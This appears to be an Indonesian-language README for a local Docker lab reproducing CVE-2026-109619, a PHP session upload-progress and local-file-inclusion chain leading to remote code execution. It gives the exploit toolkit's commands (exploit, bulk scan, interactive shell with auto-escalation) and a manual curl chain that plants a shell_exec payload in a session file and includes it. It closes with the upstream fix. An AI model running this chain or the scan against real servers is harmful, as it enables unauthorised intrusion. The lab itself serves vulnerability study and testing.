# Lab A — php2shell (CVE-2026-109619)

Reproduksi [4nuxd/php2shell](https://github.com/4nuxd/php2shell): **pre-RINIT session deserialization + LFI → RCE/shell**.

**Tidak ada form upload / file `upload.php` di lab.** Endpoint multipart memakai `view.php` yang juga berfungsi sebagai LFI.

## Komponen

| File | Peran |
|---|---|
| `Dockerfile` | `php:8.4.26-apache` (sebelum fix 8.4.27) |
| `lab.ini` | `session.upload_progress.enabled=On`, `cleanup=Off`, `save_path=/var/lib/php/sessions` |
| `www/view.php` | Satu endpoint: POST multipart (RFC1867) + GET `?file=` (LFI) |
| `www/session_inject.php` | Modul `cve109619`: tulis objek serialisasi ke session |
| `www/check_sentinel.php` | Modul `cve109619`: baca hasil `__wakeup()` |
| `www/oom_trigger.php` | Modul `cve109618`: probe OOM |
| `www/debug.php` | Recon konfigurasi PHP |
| `tools/php2shell.py` | Toolkit upstream (cve109619 / exploit / shell / scan) |

## Menjalankan

```bash
docker compose up -d --build
docker compose ps
```

- Web: <http://127.0.0.1:8090/> (teks "Lab php2shell", tanpa form)
- Recon: <http://127.0.0.1:8090/debug.php>
- LFI: <http://127.0.0.1:8090/view.php?file=/etc/hostname>

## Menguji

```bash
./test-php2shell.sh
cat evidence/php2shell-hasil-uji.txt
```

Manual:

```bash
# recon
curl -s http://127.0.0.1:8090/debug.php

# RCE: id
python3 tools/php2shell.py exploit -t http://127.0.0.1:8090 -c 'id'

# RCE: whoami + pwd + uname
python3 tools/php2shell.py exploit -t http://127.0.0.1:8090 -c 'whoami && pwd && uname -a'

# probe CVE-2026-109619
python3 tools/php2shell.py cve109619 -t http://127.0.0.1:8090 -c 'id'

# bulk scan (jawab n saat prompt open shell)
printf 'n\n' | python3 tools/php2shell.py scan --urls http://127.0.0.1:8090

# shell interaktif
python3 tools/php2shell.py shell -t http://127.0.0.1:8090 --auto-escalate
```

Expected: `RCE CONFIRMED`, `uid=33(www-data)`, scan `VULNERABLE`.

## Reproduksi manual chain (curl, tanpa upload form)

```bash
B=http://127.0.0.1:8090
printf 'AAAA' > /tmp/dummy.bin
SID=$(python3 -c 'import random,string; print("".join(random.choices(string.ascii_lowercase+string.digits,k=26)))')
PAYLOAD='<!--p2s:s--><?php echo shell_exec("id"); ?><!--p2s:e-->'
SESS="/var/lib/php/sessions/sess_$SID"

# 1) injeksi payload ke session via endpoint view.php (POST multipart)
curl -s -X POST "$B/view.php" \
  -H "Cookie: PHPSESSID=$SID" \
  --form-string "PHP_SESSION_UPLOAD_PROGRESS=$PAYLOAD" \
  --form "file=@/tmp/dummy.bin;filename=d.bin"

# 2) LFI eksekusi payload
curl -s "$B/view.php?file=$SESS"
```

Output mengandung `uid=33(www-data)`.

## Catatan

- Port `8090` di `docker-compose.yml`.
- Session dir dibuat di image (`/var/lib/php/sessions`, owner www-data).
- Tool dimodifikasi: endpoint multipart default `/view.php` (bukan `/upload.php`) agar tidak ada file upload di lab.
- Fix upstream: upgrade PHP ≥ 8.4.27 **atau** `session.upload_progress.enabled=0`.

## Membersihkan

```bash
docker compose down
```
